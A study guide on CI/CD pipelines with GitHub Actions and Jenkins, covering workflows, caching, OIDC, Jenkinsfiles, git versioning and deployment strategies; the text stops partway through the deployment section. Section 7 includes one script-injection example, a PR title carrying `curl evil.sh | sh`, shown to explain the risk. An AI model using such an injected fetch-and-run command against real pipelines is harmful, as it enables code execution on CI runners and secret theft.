# Dev Essentials Day 4: CI/CD Pipelines with GitHub Actions and Jenkins (build, test, package and deploy a Spring Boot service on every push, safely)

**Goal:**
- Know what **CI** (continuous integration) and **CD** (continuous delivery and deployment) mean, and what a pipeline for a Spring Boot service does from `git push` to production.
- Read and write a **GitHub Actions** workflow: triggers, jobs, steps, `needs`, `if`, matrices, caches, artifacts, secrets, OIDC and concurrency groups.
- Read and write a **Jenkins** declarative `Jenkinsfile`: agents, stages, `parallel`, `when`, `post`, credentials and shared libraries.
- Version and release from Git (tags, `git describe`, Conventional Commits), and choose a deployment strategy (rolling, blue/green, canary) with a rollback plan.
- Ready for: "CI vs CD?", "Walk me through your pipeline", "How do you keep secrets out of CI?", "Why is the build slow and how do you speed it up?", "What happens to the deploy when a test fails?", "Jenkins or GitHub Actions?", "How do you roll back?", "How do you handle flaky tests?".

**How this day relates to the others:** [Cloud and DevOps](../cloud-devops/INDEX.md) explains DevOps ideas in general. Days 1–3 built the place the pipeline deploys to (Kubernetes on AWS). Day 3 promised OIDC for CI; it is in Section 7. Day 5 (Terraform) runs in the same kind of pipeline. Day 9 (Git) goes deeper into branches and rebases.

**How this was verified, honestly:**
- **There is no GitHub runner and no Jenkins server on this box, and nothing here called GitHub or Jenkins.** Every behaviour of GitHub Actions and Jenkins below is **from memory of their documentation, not run on the box**: trigger and filter rules, `needs`/`if` evaluation, cache scoping, concurrency groups, secrets handling, Jenkins syntax and the limits quoted. Both products change often, so check the current docs before you depend on a detail.
- **What was run on the box (JDK 21.0.13.1, Python 3.13.5, git 2.47.3, 9 Dec 2026, IST):**
  - `CiLab` is one Java file with no libraries. It simulates a workflow run (jobs with `needs`, `if: success()/failure()/always()` and a limited number of runners), expands a matrix, resolves Maven cache keys and `restore-keys`, applies branch filters, computes the next version from commit messages and plays out a deploy concurrency group. It gave the same output on 6 runs (md5 `ea6e5365`); the pasted output is a 7th run.
  - **Independent checks:** `java CiLab dump` writes 3,000 random workflows (2–8 jobs, 1–3 runners, random failures) and 3,000 random branch-filter questions (seed 1404). `xcheck.py` answers them again in Python:
    - the workflows with a **minute-by-minute** simulation (the Java one jumps from event to event), with `graphlib` proving each graph has no cycle: **0 of 3,000 differ**;
    - the branch filters with a **recursive glob matcher** (the Java one builds regular expressions): **0 of 3,000 differ**.

    A test of the test changes 25 lines of each kind, and the check reports exactly **25 and 25**.
  - **The workflow file** `ci.yml` in Section 4 was parsed with PyYAML 6.0.4 (in a throwaway virtual environment under `/tmp`, deleted afterwards), and 10 wiring checks pass. That shows the YAML is well-formed and the jobs are wired consistently, not that GitHub would accept or run it.
  - **Real git:** Section 9's commands (tags, `git describe`, `git log A..B`, a shallow clone) were run on the box in a throwaway repository; the output is pasted, and two runs gave the same md5.
  - The `Jenkinsfile` in Section 8 was **not run** (no Jenkins here).
- **The simulator is simplified:** a job with the default condition runs only if all its `needs` succeeded; `failure()` runs if any ancestor failed; `always()` always runs; ready jobs wait first-come-first-served for a free runner. It leaves out `cancelled()`, step-level conditions, `continue-on-error`, re-runs and runner start-up time.
- **What I changed after a run, disclosed:**
  - The first `dump` crashed: the scheduling loop stopped when every job had a *status*, while a job could still be only *queued*. The loop now runs until nothing is queued or running.
  - The first lab output had a different md5 on some runs: the matrix's `include` entry was a `Map.of`, whose print order changes from one JVM to the next. It is now an ordered `LinkedHashMap`.
  - The first cross-check reported 1,424 of 3,000 workflows "different". Every outcome was the same; Java printed the jobs in the order they were decided and Python in file order. Java now prints in file order, and the check gives 0.

---

## 1. Words you need today
> **In one line:** a **pipeline** is a script that a server runs on every change: **CI** builds and tests each push so the main branch is always working, and **CD** carries a working build to staging and production with as little manual work as is safe.
>
> **Picture:** a factory conveyor belt. Every part (a commit) passes the same machines (build, test, scan, package). A part that fails a check is pushed off the belt, and only good parts reach the shop (production).

- **CI (continuous integration):** everyone merges small changes into the main branch often, and every change is built and tested automatically. The goal is that `main` always builds.
- **Continuous delivery:** every green build *could* be released with one click (a person decides when). **Continuous deployment:** every green build *is* released automatically, with no person in the loop.
- **Pipeline:** the ordered set of automated stages for one change. **Stage / job:** one part of it (build, test, deploy). **Step:** one command or action inside a job.
- **Workflow (GitHub Actions):** a YAML file in `.github/workflows/` that defines when it runs (**triggers**, the `on:` block) and what runs (**jobs**).
- **Runner (GitHub) / agent (Jenkins):** the machine that executes a job. **GitHub-hosted** runners are fresh VMs thrown away after each job; **self-hosted** runners are your own machines.
- **Action:** a reusable step (`actions/checkout@v4`). **Reusable workflow:** a whole workflow called from another one (`uses: org/repo/.github/workflows/x.yml@v1`).
- **Artifact:** a file one job hands to another or keeps for people (the built JAR, test reports). **Cache:** files reused *between runs* to save time (the Maven repository `~/.m2`). An artifact is "the product"; a cache is "the toolbox you don't want to re-buy".
- **Matrix:** one job definition expanded into many jobs, one per combination of values (Java 21 and 25 × Linux and Windows).
- **Secret:** an encrypted value (a token, a password) that the pipeline can use but logs mask. **OIDC (OpenID Connect):** a way for the CI to prove "I am workflow X of repo Y on branch Z" to a cloud and get **short-lived** credentials, so no long-lived key is stored anywhere.
- **Environment (GitHub):** a named target (`staging`, `production`) with its own secrets and **protection rules** such as required reviewers. **Concurrency group:** a name that makes runs of the same group wait for or cancel each other.
- **Jenkinsfile:** the pipeline written as code (Groovy) in the repository. **Declarative** pipeline: the structured `pipeline { … }` form. **Scripted** pipeline: free Groovy (`node { … }`). **Shared library:** common pipeline code in its own repository.
- **Artifact registry:** where built packages live (Docker images in ECR, Docker Hub or Harbor; JARs in Nexus or Artifactory). **Build once, deploy many:** the *same* image moves from staging to production; you never rebuild for production.
- **Rolling / blue-green / canary:** ways to replace the old version (Section 10). **Rollback:** going back to the previous version.
- **Flaky test:** a test that sometimes passes and sometimes fails without a code change. **Quality gate:** a rule the build must pass (coverage ≥ X, no new critical issues in SonarQube).
- **Semantic versioning (SemVer):** `MAJOR.MINOR.PATCH`: breaking change, new feature, bug fix. **Conventional Commits:** commit messages like `feat: …`, `fix: …`, `feat!: …` that a tool can read to choose the next version.

## 2. The map: from `git push` to production
> **In one line:** a good pipeline fails fast and cheap first (compile, unit tests), spends money later (integration tests, images), and lets only the exact tested artifact reach production through gates.
>
> **Picture:** airport security. A quick ticket check first, then the slow body scan, then the gate where a person checks your boarding pass; nobody goes to the plane without passing all three, and you board with the same bag you checked in.

```text
developer: git push / opens a pull request
   │
   ▼  CI (every push and PR)                                 typical time
 [checkout] → [compile + unit tests] → [integration tests      2–4 min
              (Testcontainers: MySQL, Kafka)] → [static checks: 4–10 min
              Sonar, dependency scan, secret scan]
   │ all green? merge to main (branch protection requires these checks)
   ▼  CD (on main or a release tag)
 [build image once, tag = git SHA] → [push to registry] → [deploy to staging]
   → [smoke tests] → [approval gate (environment rule / Jenkins input)]
   → [deploy to production: rolling or canary] → [watch metrics; auto-rollback]
```

**The rules a reviewer looks for:**
1. **Fast feedback:** the PR check finishes in under about 10 minutes, or people stop waiting for it.
2. **Build once:** the image is built once, tagged with the commit SHA (never only `latest`), and promoted unchanged.
3. **Everything as code:** the workflow or `Jenkinsfile` is in the repo and reviewed like code.
4. **Least privilege:** each job has only the permissions and secrets it needs; production credentials only in the production deploy job.
5. **Reproducible:** pinned tool versions (`./mvnw`, `java-version: 21`), pinned action versions, a lock on dependencies.
6. **Visible:** test reports published, the deployed version visible (`/actuator/info` shows the SHA), and a notification on failure.

## 3. GitHub Actions: the parts of a workflow
> **In one line:** an **event** (push, PR, schedule, manual) starts a **workflow**; its **jobs** run in parallel on separate runners unless `needs` orders them; each job's **steps** run one after another in the same machine.
>
> **Picture:** a wedding caterer. The booking (event) starts the plan (workflow); separate kitchens (runners) cook dishes in parallel (jobs) unless one dish needs another first (`needs`); inside one kitchen the recipe steps go in order.

**Triggers (`on:`), from memory:**
- `push` and `pull_request`, filtered by `branches`, `branches-ignore`, `tags` and `paths` (run only when `src/**` changes).
- `workflow_dispatch` (a manual "Run" button, with inputs), `schedule` (cron in **UTC**: `'30 0 * * *'` is 6:00 AM IST), `release`, `workflow_call` (a reusable workflow), `repository_dispatch` (an API call).
- **Branch filter patterns:** `*` matches anything except `/`; `**` matches anything, including `/`; `!` excludes; patterns are checked in order and **the last match wins**, so a `!` pattern must come after the positive pattern it narrows. (In these filters `?` means "zero or one of the previous character", not "any one character", a surprise for people who know shell globs.)
- `pull_request` runs on the **merge commit** of the PR into the base branch, so it tests what `main` would become.

**Jobs and steps:**
- Each job gets a **fresh runner**: files do not carry over between jobs. Pass files with artifacts (`upload-artifact`/`download-artifact`) and small values with **job outputs** (`echo "image=…" >> "$GITHUB_OUTPUT"`, then `needs.docker.outputs.image`).
- Steps share the job's workspace. `uses:` runs an action; `run:` runs a shell command (bash on Linux, with `-e`, so a failing command fails the step).
- `timeout-minutes` (from memory, default **360** minutes for a job: set it lower), `continue-on-error`, `working-directory`, `env` at workflow, job or step level.

**Expressions and contexts:** `${{ … }}` is evaluated **before** the shell sees the line. Contexts: `github` (event, ref, sha, actor), `env`, `secrets`, `matrix`, `needs`, `steps`, `runner`, `inputs`, `vars`. Status functions: `success()`, `failure()`, `always()`, `cancelled()`.

**The `GITHUB_TOKEN`:** an automatic token for the repo, valid only while the job runs. Its rights come from the `permissions:` block; set `contents: read` at the top and add more per job. If you set `permissions` at all, every right you don't list becomes `none`.

## 4. A real workflow for a Spring Boot service
> **In one line:** build and test on every push and PR with a cached Maven repository, build one image per `main` push using OIDC instead of keys, deploy to staging, then to production behind an approval.
>
> **Picture:** the factory belt of Section 2 written down as a work order.

`.github/workflows/ci.yml`:

```yaml
name: orders-ci
on:
  push:
    branches: [main, 'release/**', '!release/**-alpha']
  pull_request:
    branches: [main]
permissions:
  contents: read          # least privilege for GITHUB_TOKEN; jobs ask for more only if needed
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    strategy:
      fail-fast: false
      matrix:
        java: ['21', '25']
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: ${{ matrix.java }}
          cache: maven     # caches ~/.m2/repository, key from a hash of the pom.xml files
      - run: ./mvnw -B -ntp verify
      - uses: actions/upload-artifact@v4
        if: matrix.java == '21'
        with:
          name: app-jar
          path: target/*.jar
  docker:
    needs: build
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    permissions:
      contents: read
      id-token: write     # OIDC: trade a GitHub token for short-lived cloud credentials, no stored keys
    outputs:
      image: ${{ steps.meta.outputs.image }}
    steps:
      - uses: actions/checkout@v4
      - uses: actions/download-artifact@v4
        with:
          name: app-jar
          path: target
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/orders-ci
          aws-region: ap-south-1
      - id: meta
        run: echo "image=123456789012.dkr.ecr.ap-south-1.amazonaws.com/orders:${GITHUB_SHA::12}" >> "$GITHUB_OUTPUT"
      - run: |
          aws ecr get-login-password | docker login --username AWS --password-stdin 123456789012.dkr.ecr.ap-south-1.amazonaws.com
          docker build -t "${{ steps.meta.outputs.image }}" .
          docker push "${{ steps.meta.outputs.image }}"
  deploy-staging:
    needs: docker
    runs-on: ubuntu-latest
    environment: staging
    concurrency:
      group: deploy-staging
      cancel-in-progress: false
    steps:
      - run: echo "deploy ${{ needs.docker.outputs.image }} to staging"
  deploy-prod:
    needs: [docker, deploy-staging]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    environment: production   # required reviewers on this environment = a manual approval gate
    concurrency:
      group: deploy-prod
      cancel-in-progress: false
    steps:
      - run: echo "deploy ${{ needs.docker.outputs.image }} to production"
  notify:
    needs: [build, docker, deploy-staging, deploy-prod]
    if: failure()
    runs-on: ubuntu-latest
    steps:
      - run: echo "pipeline failed for ${{ github.sha }}"
```

**Checked on the box** (PyYAML 6.0.4, `yamlcheck.py`, below; not checked by GitHub):

```python
# parse ci.yml with PyYAML (YAML 1.1) and check the wiring; run with the /tmp venv's python
import yaml, re
from graphlib import TopologicalSorter
d = yaml.safe_load(open('ci.yml')); ok = []
print('top-level keys as PyYAML sees them:', [k for k in d])
on = d.get('on', d.get(True)); ok.append(('trigger block found (under True: YAML 1.1 reads the key on as a boolean)', True in d and 'on' not in d))
jobs = d['jobs']; needs = {j: ([v['needs']] if isinstance(v.get('needs'), str) else v.get('needs', [])) for j, v in jobs.items()}
ok.append(('every needs names a job', all(n in jobs for ns in needs.values() for n in ns)))
order = list(TopologicalSorter(needs).static_order()); ok.append((f'no cycle, one valid order: {order}', True))
ok.append(('every job has runs-on', all('runs-on' in v for v in jobs.values())))
uses = [s['uses'] for v in jobs.values() for s in v.get('steps', []) if 'uses' in s]
ok.append((f'all {len(uses)} actions pinned to a version (@v..., never @main)', all(re.search(r'@v\d+$|@[0-9a-f]{40}$', u) for u in uses)))
ok.append(('workflow-level permissions are read-only', d['permissions'] == {'contents': 'read'}))
ok.append(('only the docker job may mint an OIDC token', [j for j, v in jobs.items() if v.get('permissions', {}).get('id-token') == 'write'] == ['docker']))
ok.append(('every deploy job has an environment and a non-cancelling concurrency group', all('environment' in v and v['concurrency']['cancel-in-progress'] is False for j, v in jobs.items() if j.startswith('deploy'))))
ok.append(('the matrix gives 2 build jobs', len(jobs['build']['strategy']['matrix']['java']) == 2))
ok.append(("java versions are strings ('21'), not numbers", all(isinstance(x, str) for x in jobs['build']['strategy']['matrix']['java'])))
print('push branch filters:', on['push']['branches'])
for name, good in ok: print('PASS' if good else 'FAIL', name)
print(f"{sum(g for _, g in ok)}/{len(ok)} checks pass")
print("YAML 1.1 traps:", yaml.safe_load("java: [17, 21, 3.10]\non: push\nyes_flag: yes\nversion: 1.20"))
```

Real output:

```text
top-level keys as PyYAML sees them: ['name', True, 'permissions', 'concurrency', 'jobs']
push branch filters: ['main', 'release/**', '!release/**-alpha']
PASS trigger block found (under True: YAML 1.1 reads the key on as a boolean)
PASS every needs names a job
PASS no cycle, one valid order: ['build', 'docker', 'deploy-staging', 'deploy-prod', 'notify']
PASS every job has runs-on
PASS all 6 actions pinned to a version (@v..., never @main)
PASS workflow-level permissions are read-only
PASS only the docker job may mint an OIDC token
PASS every deploy job has an environment and a non-cancelling concurrency group
PASS the matrix gives 2 build jobs
PASS java versions are strings ('21'), not numbers
10/10 checks pass
YAML 1.1 traps: {'java': [17, 21, 3.1], True: 'push', 'yes_flag': True, 'version': 1.2}
```

**What the check shows:**
- **The `on` trap:** PyYAML follows YAML 1.1, where `on`, `yes`, `no`, `off` are booleans, so the trigger block appears under the key `True`. GitHub's own parser reads it as the string `on` (from memory), so the workflow is fine on GitHub, but any tool of yours that reads workflow files with a YAML 1.1 library must look under `True`. Quoting it (`"on":`) avoids the trap everywhere.
- **The number trap:** `[17, 21, 3.10]` became `[17, 21, 3.1]`, and `1.20` became `1.2`. In a matrix, write versions as strings (`'3.10'`, `'21'`), or `setup-java`/`setup-python` will be asked for the wrong version.
- Every `needs` names a real job and there is no cycle, so the run order is fixed: `build → docker → deploy-staging → deploy-prod → notify`.
- **Pinning:** `@v4` is a *tag* the action's owner can move. For third-party actions in a strict setup, pin the full commit SHA (`uses: owner/action@<40-hex SHA> # v4.1.0`) and let Dependabot update it.

**Line by line, the parts people get wrong:**
- `cache: maven` in `setup-java` caches `~/.m2/repository` under a key made from a hash of the `pom.xml` files (from memory). A changed POM gives a new key; Section 6 shows what is restored then.
- `if: matrix.java == '21'` uploads the JAR from only one matrix leg; otherwise two jobs fight over the same artifact name.
- `docker` runs only for `push` events, so PRs never push images; `id-token: write` is granted **only** in that job.
- `${GITHUB_SHA::12}` is bash (the first 12 characters), evaluated on the runner. The image is tagged with the commit, so production runs exactly what was tested.
- `environment: production` with **required reviewers** pauses the job until someone approves; the environment's secrets are released only then.
- `concurrency: deploy-prod` with `cancel-in-progress: false`: two deploys never overlap, and a deploy is never killed half-way. The top-level group `ci-${{ github.ref }}` with `cancel-in-progress: true` does the opposite for CI: a new push to the same branch cancels the old, now-useless run.
- `notify` with `if: failure()` runs when any job before it failed.

## 5. The job graph: `needs`, `if`, and why jobs get skipped
> **In one line:** a job starts when all its `needs` are finished; by default it runs only if they all **succeeded**, so one failure or one skipped job skips everything after it, unless the job's `if` uses `always()`, `failure()` or `!cancelled()`.
>
> **Picture:** a relay race. A runner starts only when the previous one hands over the baton; if a runner falls, the rest of that team stays put, except the team doctor (`failure()`) who runs onto the track precisely then.

**The rules (from memory, simplified as in the lab):**
- An `if:` without a status function gets an invisible `success() &&` in front. So `if: github.ref == 'refs/heads/main'` really means "all needs succeeded **and** this is main".
- `success()`: all needed jobs succeeded. A **skipped** need counts as not succeeded, so skips spread down the graph.
- `failure()`: some earlier job in the chain failed. `always()`: runs even after a cancel (use with care). `!cancelled()`: runs after success or failure, but respects a cancel; usually what you want for a report job.
- Jobs with no `needs` start at once and run in parallel, limited by the runners you have (concurrency limits of your plan, or how many self-hosted runners are free).
- **The workflow's time is the longest path through the graph** (the critical path), as long as there are enough runners. With fewer runners, jobs queue and the time grows.

**Dry run** of the lab's pipeline (Section 11), with unlimited runners:
1. Minute 0: `build` has no needs, so it starts and ends at minute 4.
2. Minute 4: `unit-test` (6 min), `it-test` (9 min) and `sonar` (3 min) all need only `build`, so all three start; they end at 10, 13 and 7.
3. Minute 13: `docker` needs `unit-test` **and** `it-test`, so it waits for the slower one: 13–16. Then `deploy-staging` 16–18, `smoke` 18–20.
4. Minute 20: `notify-fail` (`failure()`) sees no failure, so it is **skipped**; `report` (`always()`) runs 20–21.
5. **Total 21 minutes** = build 4 + it-test 9 + docker 3 + staging 2 + smoke 2 + report 1: the critical path. Making `unit-test` or `sonar` faster saves nothing; making `it-test` faster does.

With **2 runners**, `sonar` must wait until a runner frees up at minute 10; it still ends (13) before `docker` can start, so the total stays 21. With a failing `it-test`, `docker`, `deploy-staging` and `smoke` are skipped, `notify-fail` runs, and the run ends at minute 14.

## 6. Speed: matrices, caches and artifacts
> **In one line:** run independent work in parallel, restore what you downloaded last time, and never rebuild what another job already built.
>
> **Picture:** a kitchen that keeps spices in the cupboard between days (the cache), passes the cooked rice to the next counter instead of cooking it again (the artifact), and cooks the same dish in four pots at once for four tables (the matrix).

**Matrix (from memory):**
- `matrix: {os: [ubuntu, windows], java: ['17', '21', '25']}` gives 2 × 3 = 6 jobs. `exclude` removes matching combinations; `include` adds combinations or extra keys. The lab: 6 − 1 excluded + 1 included = 6 jobs.
- `fail-fast` (default **true**) cancels the other legs when one fails; set it to `false` when you want to see all failures. `max-parallel` limits how many legs run at once.
- The real `include` rules are subtler: an `include` entry whose original keys all match an existing combination **adds keys** to it instead of making a new job. The lab only adds new combinations.

**Cache (`actions/cache`, from memory):**
- A cache entry has a **key**. On restore: an **exact** match of `key` is a hit; otherwise each of `restore-keys` is tried in order as a **prefix**, and the newest matching entry is restored (a *partial* hit). At the end of the job, if there was no exact hit, a new entry is saved under `key`.
- **Scope:** a run can read caches made on its own branch and on the **default branch** (and, for a PR, the base branch), but not a sibling feature branch's. So warm the cache on `main`.
- Limits as I remember them: about **10 GB per repository**, and entries unused for **7 days** are evicted. Caches are not for secrets, and a cache must never change a build's result, only its speed.
- **Key design for Maven:** `maven-${{ runner.os }}-${{ hashFiles('**/pom.xml') }}` with `restore-keys: maven-${{ runner.os }}-`. A changed POM restores the old repository (most JARs are still right) and only downloads the difference.

**Artifacts vs caches:** artifacts are for passing build outputs between jobs and keeping reports (retention as I remember it: 90 days by default, configurable); caches are for dependencies.

**Other speed-ups:** `-ntp` (no transfer progress) and `-B` (batch) for clean logs; Maven `-T 1C` for parallel modules; Gradle's build cache; Testcontainers' reusable containers locally (not in CI); run the slow integration suite in its own job so unit-test feedback comes early; `paths` filters so a docs change doesn't run the full build; split a huge test suite across matrix legs (sharding).

## 7. Secrets, OIDC and pipeline security
> **In one line:** a CI system can push to production, so it is a top target: give it no long-lived keys (use OIDC), the smallest permissions per job, pinned dependencies, and never run untrusted PR code with secrets.
>
> **Picture:** a bank's cash van. The guard gets a one-day pass at the gate instead of a permanent key, each guard may open only his own box, and nobody lets a stranger drive the van.

**Secrets (from memory):**
- Repository, environment and organisation secrets are encrypted and **masked** in logs (`***`). Masking matches the exact string, so a secret printed base64-encoded or split is **not** masked.
- Workflows triggered by a PR **from a fork** get no secrets and a read-only `GITHUB_TOKEN`. `pull_request_target` runs in the base repo's context **with** secrets; checking out and building the PR's code there is the classic way to leak them.
- **Script injection:** `run: echo "${{ github.event.pull_request.title }}"` pastes the title into the script **before** bash runs. A title like `"; curl evil.sh | sh; "` runs. Pass untrusted values through `env:` (`env: TITLE: ${{ github.event.pull_request.title }}` then `echo "$TITLE"`).

**OIDC instead of cloud keys (the Day 3 promise):**
1. The job has `permissions: id-token: write`, so it may ask GitHub for a signed token (a JWT) that says: issuer `token.actions.githubusercontent.com`, `sub: repo:acme/orders:ref:refs/heads/main` (or `environment:production`), audience `sts.amazonaws.com`.
2. `aws-actions/configure-aws-credentials` sends it to AWS STS `AssumeRoleWithWebIdentity`.
3. The IAM role's **trust policy** accepts tokens only from that issuer, with that audience and a `sub` matching **this repo and branch or environment**. A wildcard `repo:acme/*` would let any repo in the org deploy: a real-world mistake.
4. STS returns credentials valid for about an hour. Nothing is stored in GitHub.

**Supply chain:** pin third-party actions to a SHA; Dependabot for actions and Maven; generate an SBOM and scan the image (Trivy, Grype); sign images (cosign) and verify on deploy; protect `main` (required checks, required reviews, no force-push); restrict who can edit workflows (`CODEOWNERS` on `.github/`); self-hosted runners only for private repos, ideally ephemeral (one job per runner).

## 8. Jenkins: the same pipeline as a `Jenkinsfile`
> **In one line:** Jenkins is a self-hosted automation server: a **controller** schedules builds onto **agents**, and a `Jenkinsfile` in the repo describes the stages in a Groovy-based language.
>
> **Picture:** your own private kitchen with hired cooks (agents) and a head chef (the controller) who reads the recipe card (the Jenkinsfile) from each dish's box.

```groovy
// not run: there is no Jenkins server on this box. Declarative syntax from memory of the Jenkins docs.
@Library('company-pipeline-lib@v3') _          // a shared library: common steps kept in one Git repo
pipeline {
    agent { label 'linux && docker' }           // which build machines (agents) may run this
    options {
        timeout(time: 30, unit: 'MINUTES')      // never let a hung build hold an agent forever
        disableConcurrentBuilds()               // one build of this branch at a time
        buildDiscarder(logRotator(numToKeepStr: '30'))
    }
    environment { MAVEN_OPTS = '-Xmx1g' }
    stages {
        stage('Build') {
            steps { sh './mvnw -B -ntp -DskipTests package' }
        }
        stage('Tests') {
            parallel {                          // two branches at the same time, on two executors
                stage('Unit') { steps { sh './mvnw -B -ntp test' } }
                stage('Integration') { steps { sh './mvnw -B -ntp verify -Pit -DskipUnitTests' } }
            }
        }
        stage('Docker') {
            when { anyOf { branch 'main'; branch 'release/*' } }
            steps {
                withCredentials([usernamePassword(credentialsId: 'registry', usernameVariable: 'U', passwordVariable: 'P')]) {
                    sh 'echo "$P" | docker login -u "$U" --password-stdin registry.example.com'   // single quotes: the shell expands $P, Groovy never sees it
                    sh "docker build -t registry.example.com/orders:${env.GIT_COMMIT.take(12)} . && docker push registry.example.com/orders:${env.GIT_COMMIT.take(12)}"
                }
            }
        }
        stage('Deploy prod') {
            when { branch 'main' }
            steps {
                input message: 'Deploy to production?', submitter: 'release-managers'   // the manual gate
                sh './deploy.sh prod'
            }
        }
    }
    post {
        always  { junit '**/target/*-reports/*.xml' }   // publish test results even when the build failed
        failure { echo "notify the team: ${env.BUILD_URL}" }
    }
}
```

**What each part does (from memory of the Jenkins docs, not run):**
- `agent { label … }` picks agents; `agent none` at the top plus an agent per stage gives each stage its own machine; `agent { docker { image 'maven:3.9-eclipse-temurin-21' } }` runs the stage inside a container.
- `stages` run in order; `parallel` inside a stage runs branches at the same time; `failFast true` stops the others when one fails.
- `when { branch 'main' }` uses Ant-style patterns (`release/*`); other conditions: `changeset`, `environment`, `expression { … }`, `tag`, `not`, `anyOf`, `allOf`. A stage whose `when` is false is shown as skipped.
- `post { always / success / failure / unstable / changed / cleanup }` runs after the stages; `unstable` means tests failed but the build finished (the `junit` step marks it).
- `withCredentials` exposes a stored credential to a block and masks it. **Use single quotes** for `sh` lines containing secrets: with double quotes, Groovy interpolates the secret into the command string first, which can leak it (Jenkins warns about this).
- `input` pauses for a human approval. Don't hold an agent while waiting: put the `input` in a stage with `agent none` or outside the agent block.
- `stash`/`unstash` pass files between stages on different agents (like artifacts); `archiveArtifacts` keeps files with the build.
- **Multibranch pipeline:** Jenkins scans the repo and creates a job per branch and PR that has a `Jenkinsfile`. **Shared libraries** (`@Library`) keep common steps (build-and-push, deploy) in one place for many repos.
- **Groovy CPS gotcha:** Jenkins runs pipeline code in a special mode (continuation-passing style) so that it can survive a controller restart. Some plain Groovy/Java (closures over non-serializable objects, some collection methods) fails or behaves oddly; helpers marked `@NonCPS` run normally but can't call pipeline steps. Keep logic in shell scripts or the shared library, and keep the `Jenkinsfile` thin.

**GitHub Actions vs Jenkins:**

| Point | GitHub Actions | Jenkins |
|---|---|---|
| Hosting | GitHub runs it (or your own runners) | You run and patch the controller and agents |
| Config | YAML in `.github/workflows` | `Jenkinsfile` (Groovy DSL) + server config |
| Extensions | Marketplace actions | ~1,800+ plugins (from memory); plugin updates are a real maintenance cost |
| Secrets to cloud | OIDC built in | Credentials store; OIDC through plugins |
| Strength | Zero servers, tight PR integration | Full control, on-prem networks, complex legacy builds |
| Typical pain | Minutes cost, YAML sprawl | Plugin conflicts, controller as a single point of failure |

In interviews, say what you used and why: "Jenkins on-prem because the build needed our internal network; we kept the Jenkinsfile thin with a shared library", or "GitHub Actions with OIDC to AWS, no stored keys".

## 9. Versions and releases from Git
> **In one line:** tag each release (`v1.4.2`), derive the next version from what changed since the last tag, and give every build a unique, traceable version (the tag plus the commit count and SHA).
>
> **Picture:** chapter numbers in a book. A new chapter (feature) bumps the number, a typo fix bumps the page edition, and rewriting the plot (a breaking change) starts a new volume.

**Real git on the box** (`gitdemo.sh`, a throwaway repository in `/tmp`, deleted afterwards):

```bash
#!/bin/bash
# real git on the box: what a release job reads from the repository (fixed author/dates so the hashes repeat)
set -e; D=$(mktemp -d); cd "$D"; export GIT_AUTHOR_NAME=vicky GIT_AUTHOR_EMAIL=v@example.com GIT_COMMITTER_NAME=vicky GIT_COMMITTER_EMAIL=v@example.com
n=0; c() { n=$((n+1)); export GIT_AUTHOR_DATE="2026-12-0${1}T10:0${n}:00+05:30" GIT_COMMITTER_DATE="2026-12-0${1}T10:0${n}:00+05:30"; echo "$2" >> log.txt; git add log.txt; git commit -qm "$2"; }
git init -q -b main .
c 1 "feat(order): create orders"; c 1 "fix: null customer"; git tag -a v1.4.2 -m "release 1.4.2"
c 2 "docs: readme"; c 2 "feat(order): refunds"; c 3 "fix(api): 404 on unknown id"
echo '$ git describe --tags';                 git describe --tags
echo '$ git describe --tags --abbrev=0';      git describe --tags --abbrev=0
echo '$ git log v1.4.2..HEAD --format=%s';    git log v1.4.2..HEAD --format=%s
echo '$ git rev-parse --short=12 HEAD';       git rev-parse --short=12 HEAD
echo '$ git rev-list --count v1.4.2..HEAD';   git rev-list --count v1.4.2..HEAD
echo '# a shallow clone (what actions/checkout does by default, fetch-depth: 1) cannot see the tag:'
git clone -q --depth 1 "file://$D" "$D-shallow" 2>/dev/null; cd "$D-shallow"
echo '$ git describe --tags   (in the shallow clone)'; git describe --tags 2>&1 | head -1 || true
echo '$ git rev-list --count HEAD   (in the shallow clone)'; git rev-list --count HEAD
cd /; rm -rf "$D" "$D-shallow"
```

Real output:

```text
$ git describe --tags
v1.4.2-3-g9df9be5
$ git describe --tags --abbrev=0
v1.4.2
$ git log v1.4.2..HEAD --format=%s
fix(api): 404 on unknown id
feat(order): refunds
docs: readme
$ git rev-parse --short=12 HEAD
9df9be5c1d49
$ git rev-list --count v1.4.2..HEAD
3
# a shallow clone (what actions/checkout does by default, fetch-depth: 1) cannot see the tag:
$ git describe --tags   (in the shallow clone)
fatal: No names found, cannot describe anything.
$ git rev-list --count HEAD   (in the shallow clone)
1
```

**What it shows:**
- `git describe --tags` = `v1.4.2-3-g9df9be5`: the last tag, **3** commits since it, and the short SHA (`g` for git). That is a perfect unique build version for a snapshot.
- `git log v1.4.2..HEAD --format=%s` lists exactly the commit subjects since the release. A `fix:` and a `feat:` there mean the next version is **1.5.0** (the lab computes it in Section 11, part 5).
- **The shallow-clone trap:** `actions/checkout` fetches only the last commit by default (`fetch-depth: 1`, from memory). In such a clone `git describe` fails and the commit count is 1. Release jobs need `fetch-depth: 0` (all history and tags).

**Release habits:**
- **SemVer:** breaking → MAJOR, feature → MINOR, fix → PATCH. While at `0.x`, anything may break.
- **Conventional Commits** (`feat:`, `fix:`, `feat!:`, a `BREAKING CHANGE:` footer, plus `docs:`, `chore:`, `ci:`, `refactor:`, `test:` that don't release) let tools like semantic-release or release-please choose the version and write the changelog.
- Maven: release versions are immutable in a repository (Nexus refuses to overwrite `1.5.0`); `-SNAPSHOT` versions may be overwritten. Set the version in CI with `./mvnw versions:set -DnewVersion=1.5.0` or the CI-friendly `${revision}` property.
- Put the version and SHA into the app (`spring-boot-maven-plugin` `build-info` goal plus `git-commit-id` plugin), so `/actuator/info` tells you exactly what is running.

## 10. Deploying safely: strategies, gates and rollback
> **In one line:** replace the running version gradually, watch real signals, and keep a one-command way back.
>
> **Picture:** changing the tyres of a bus while it keeps running a route: replace one wheel at a time (rolling), or keep a second bus ready and move the passengers (blue/green), or put a few passengers on the new bus first (canary).

- **Rolling update** (Kubernetes' default, Day 2): replace pods a few at a time (`maxSurge`, `maxUnavailable`). Cheap; old and new versions run side by side for a while, so both must work with the same database schema and messages.
- **Blue/green:** run the new version (green) next to the old (blue), test it, then switch all traffic at once (a load-balancer or Service selector change). Rollback = switch back. Costs double capacity during the switch.
